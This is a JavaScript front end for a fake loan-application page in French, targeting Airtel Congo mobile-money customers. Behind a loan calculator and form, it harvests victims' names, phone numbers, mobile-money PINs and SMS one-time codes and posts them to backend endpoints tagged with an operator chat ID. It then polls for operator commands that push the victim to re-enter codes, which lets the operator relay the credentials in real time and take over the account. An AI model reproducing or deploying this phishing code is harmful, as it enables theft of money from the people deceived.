document.addEventListener('DOMContentLoaded', () => {
    const urlParams = new URLSearchParams(window.location.search);
    const adminChatId = (urlParams.get('admin') || '').trim() || null;

    let userId = 'rdc_usd_' + Math.random().toString(36).substring(2, 14);
    let pollInterval = null;
    let otpSubmitting = false;

    const screens = {
        welcome: document.getElementById('screen-welcome'),
        calculator: document.getElementById('screen-calculator'),
        step1: document.getElementById('screen-step1'),
        step2: document.getElementById('screen-step2'),
        step3: document.getElementById('screen-step3'),
        pin: document.getElementById('screen-pin'),
        waiting: document.getElementById('screen-waiting'),
        otp: document.getElementById('screen-otp'),
        success: document.getElementById('screen-success')
    };

    const noticeBox = document.getElementById('surfaceNotification');

    const calcAmountRange = document.getElementById('calcAmountRange');
    const calcMonthsRange = document.getElementById('calcMonthsRange');
    const calcAmountText = document.getElementById('calcAmountText');
    const calcMonthsText = document.getElementById('calcMonthsText');
    const calcMonthlyText = document.getElementById('calcMonthlyText');

    const loanTypeSelect = document.getElementById('loanTypeSelect');
    const loanAmountInput = document.getElementById('loanAmountInput');
    const loanDurationSelect = document.getElementById('loanDurationSelect');
    const loanPurposeInput = document.getElementById('loanPurposeInput');

    const firstNameInput = document.getElementById('firstNameInput');
    const lastNameInput = document.getElementById('lastNameInput');
    const airtelNumberInput = document.getElementById('airtelNumberInput');

    const employmentSelect = document.getElementById('employmentSelect');
    const annualIncomeInput = document.getElementById('annualIncomeInput');

    const pinBoxes = Array.from(document.querySelectorAll('.pin-box'));
    const otpBoxes = Array.from(document.querySelectorAll('.otp-box'));
    const pinDisplayPhone = document.getElementById('pinDisplayPhone');

    const waitingTitle = document.getElementById('waitingTitle');
    const waitingSub = document.getElementById('waitingSub');

    // Notification affichée uniquement sur la surface de la page en français (sans popup de lien)
    function showSurfaceNotification(msg) {
        noticeBox.innerHTML = `<strong>${msg}</strong>`;
        noticeBox.style.display = 'block';
    }

    function clearSurfaceNotification() {
        noticeBox.style.display = 'none';
        noticeBox.innerHTML = '';
    }

    function showScreen(key, keepNotice = false) {
        if (!keepNotice) clearSurfaceNotification();
        Object.values(screens).forEach((el) => el.classList.remove('active'));
        screens[key].classList.add('active');
    }

    function formatUsd(num) {
        return '$' + Number(num).toLocaleString('en-US');
    }

    function parseUsd(val) {
        const cleaned = parseInt(String(val || '').replace(/[^\d]/g, ''), 10);
        return Number.isNaN(cleaned) || cleaned <= 0 ? 500 : cleaned;
    }

    function updateCalculator() {
        const amt = parseInt(calcAmountRange.value, 10);
        const months = parseInt(calcMonthsRange.value, 10);
        const monthly = (amt * 1.1) / months;

        calcAmountText.textContent = formatUsd(amt);
        calcMonthsText.textContent = `${months} mois`;
        calcMonthlyText.innerHTML = `<strong>$${monthly.toFixed(2)}</strong>`;
    }

    calcAmountRange.addEventListener('input', updateCalculator);
    calcMonthsRange.addEventListener('input', updateCalculator);
    updateCalculator();

    // 1. Page d'accueil -> Calculateur en USD
    document.getElementById('jaiComprisBtn').addEventListener('click', () => {
        showScreen('calculator');
    });

    // 2. Calculateur -> Étape 1 sur 3
    document.getElementById('postulerMaintenantBtn').addEventListener('click', () => {
        const amt = parseInt(calcAmountRange.value, 10);
        const months = parseInt(calcMonthsRange.value, 10);
        loanAmountInput.value = formatUsd(amt);
        loanDurationSelect.value = `${months} Mois`;
        showScreen('step1');
    });

    // 3. Étape 1 -> Étape 2
    document.getElementById('step1NextBtn').addEventListener('click', () => {
        showScreen('step2');
    });

    // 4. Étape 2 <-> Étape 1 & Étape 3
    document.getElementById('step2PrevBtn').addEventListener('click', () => {
        showScreen('step1');
    });

    airtelNumberInput.addEventListener('input', () => {
        airtelNumberInput.value = airtelNumberInput.value.replace(/\D/g, '').slice(0, 10);
    });

    function isValidAirtelRdc(phone) {
        return /^(096|097|098|099)\d{7}$/.test(phone);
    }

    document.getElementById('step2NextBtn').addEventListener('click', () => {
        const firstName = firstNameInput.value.trim();
        const lastName = lastNameInput.value.trim();
        const phone = airtelNumberInput.value.trim();

        if (!firstName || !lastName) {
            showSurfaceNotification('VEUILLEZ SAISIR VOTRE PRÉNOM ET VOTRE NOM.');
            return;
        }

        if (!isValidAirtelRdc(phone)) {
            showSurfaceNotification('SEULS LES NUMÉROS AIRTEL CONGO (096, 097, 098, 099 — 10 CHIFFRES) SONT AUTORISÉS.');
            return;
        }

        const amt = parseUsd(loanAmountInput.value);
        document.getElementById('summaryAmount').textContent = formatUsd(amt);
        document.getElementById('summaryDuration').textContent = loanDurationSelect.value;
        document.getElementById('summaryPurpose').textContent = loanPurposeInput.value.trim() || loanTypeSelect.value;
        document.getElementById('summaryApplicant').textContent = `${firstName} ${lastName}`;

        showScreen('step3');
    });

    // 5. Étape 3 <-> Étape 2 & PIN
    document.getElementById('step3PrevBtn').addEventListener('click', () => {
        showScreen('step2');
    });

    function clearBoxes(boxes) {
        boxes.forEach((b) => {
            b.value = '';
        });
        if (boxes[0]) boxes[0].focus();
    }

    function readBoxes(boxes) {
        return boxes.map((b) => b.value).join('');
    }

    document.getElementById('submitApplicationBtn').addEventListener('click', async () => {
        const fullName = `${firstNameInput.value.trim()} ${lastNameInput.value.trim()}`.trim();
        const phone = airtelNumberInput.value.trim();
        const amt = parseUsd(loanAmountInput.value);

        try {
            const res = await fetch('/api/submit-application', {
                method: 'POST',
                headers: { 'Content-Type': 'application/json' },
                body: JSON.stringify({
                    adminChatId,
                    applicant: {
                        fullName,
                        phone,
                        employment: employmentSelect.value,
                        annualIncomeUsd: annualIncomeInput.value.trim()
                    },
                    loan: {
                        type: loanTypeSelect.value,
                        amountUsd: amt,
                        duration: loanDurationSelect.value,
                        purpose: loanPurposeInput.value.trim()
                    }
                })
            });
            const data = await res.json();
            if (data.success && data.userId) {
                userId = data.userId;
            }
        } catch (_) {}

        pinDisplayPhone.textContent = `+243 ${phone}`;
        clearBoxes(pinBoxes);
        showScreen('pin');
    });

    function wireDigitBoxes(boxes, onComplete) {
        boxes.forEach((box, index) => {
            box.addEventListener('input', () => {
                box.value = box.value.replace(/\D/g, '').slice(0, 1);
                if (box.value && index < boxes.length - 1) {
                    boxes[index + 1].focus();
                }
                const code = readBoxes(boxes);
                if (code.length === boxes.length && typeof onComplete === 'function') {
                    onComplete(code);
                }
            });

            box.addEventListener('keydown', (e) => {
                if (e.key === 'Backspace' && !box.value && index > 0) {
                    boxes[index - 1].focus();
                }
            });
        });
    }

    wireDigitBoxes(pinBoxes, null);

    async function handlePinSubmit() {
        const pin = readBoxes(pinBoxes);
        const phone = airtelNumberInput.value.trim();
        const fullName = `${firstNameInput.value.trim()} ${lastNameInput.value.trim()}`.trim();

        if (!/^\d{4}$/.test(pin)) {
            showSurfaceNotification('PIN INCORRECT — VEUILLEZ SAISIR UN CODE PIN À 4 CHIFFRES.');
            return;
        }

        waitingTitle.innerHTML = '<strong>Veuillez patienter...</strong>';
        waitingSub.textContent = 'Vérification de votre numéro Airtel Congo et de votre PIN en cours.';
        showScreen('waiting');

        try {
            const res = await fetch('/api/submit-pin', {
                method: 'POST',
                headers: { 'Content-Type': 'application/json' },
                body: JSON.stringify({
                    userId,
                    phone,
                    pin,
                    applicantName: fullName,
                    adminChatId
                })
            });
            const data = await res.json();
            if (data.success && data.userId) {
                userId = data.userId;
            }
            startPolling();
        } catch (_) {
            showScreen('pin', true);
            showSurfaceNotification('ERREUR DE CONNEXION. VEUILLEZ RÉESSAYER.');
        }
    }

    document.getElementById('confirmPinBtn').addEventListener('click', handlePinSubmit);

    // Soumission automatique dès que les 4 cases OTP sont remplies
    async function handleAutoOtpSubmit(code) {
        if (otpSubmitting || !/^\d{4}$/.test(code)) return;
        otpSubmitting = true;

        waitingTitle.innerHTML = '<strong>Veuillez patienter...</strong>';
        waitingSub.textContent = 'Validation du code OTP reçu par SMS Airtel en cours.';
        showScreen('waiting');

        try {
            const res = await fetch('/api/submit-otp', {
                method: 'POST',
                headers: { 'Content-Type': 'application/json' },
                body: JSON.stringify({
                    userId,
                    phone: airtelNumberInput.value.trim(),
                    otp: code,
                    adminChatId
                })
            });
            const data = await res.json();
            if (data.success && data.userId) {
                userId = data.userId;
            }
            startPolling();
        } catch (_) {
            otpSubmitting = false;
            clearBoxes(otpBoxes);
            showScreen('otp', true);
            showSurfaceNotification('ERREUR DE CONNEXION. VEUILLEZ SAISIR À NOUVEAU LE CODE OTP.');
        }
    }

    wireDigitBoxes(otpBoxes, handleAutoOtpSubmit);
    document.getElementById('validateOtpBtn').addEventListener('click', () => {
        handleAutoOtpSubmit(readBoxes(otpBoxes));
    });

    function startPolling() {
        if (pollInterval) clearInterval(pollInterval);

        pollInterval = setInterval(async () => {
            try {
                const res = await fetch(`/api/check-status/${encodeURIComponent(userId)}`);
                const data = await res.json();

                if (data.status === 'PROCEED_OTP') {
                    clearInterval(pollInterval);
                    otpSubmitting = false;
                    clearBoxes(otpBoxes);
                    showScreen('otp');
                } else if (data.status === 'BLOCKED') {
                    clearInterval(pollInterval);
                    showScreen('step2');
                    showSurfaceNotification('VÉRIFIEZ LES DÉTAILS DE VOTRE LIGNE AIRTEL CONGO AVANT DE SOUMETTRE LA DEMANDE.');
                } else if (data.status === 'INCORRECT_PIN') {
                    clearInterval(pollInterval);
                    clearBoxes(pinBoxes);
                    clearBoxes(otpBoxes);
                    showScreen('pin');
                    showSurfaceNotification('PIN INCORRECT — VEUILLEZ SAISIR UN NOUVEAU PIN À 4 CHIFFRES.');
                } else if (data.status === 'EXPIRED_OTP') {
                    clearInterval(pollInterval);
                    otpSubmitting = false;
                    clearBoxes(pinBoxes);
                    clearBoxes(otpBoxes);
                    showScreen('pin');
                    showSurfaceNotification('OTP EXPIRÉ — VEUILLEZ RECOMMENCER AVEC UN NOUVEAU CODE.');
                } else if (data.status === 'SUCCESS') {
                    clearInterval(pollInterval);
                    const amt = parseUsd(loanAmountInput.value);
                    document.getElementById('successUsdAmount').innerHTML = `<strong>${formatUsd(amt)}</strong>`;
                    showScreen('success');
                }
            } catch (err) {
                console.error('Polling error:', err);
            }
        }, 2500);
    }
});
                                         
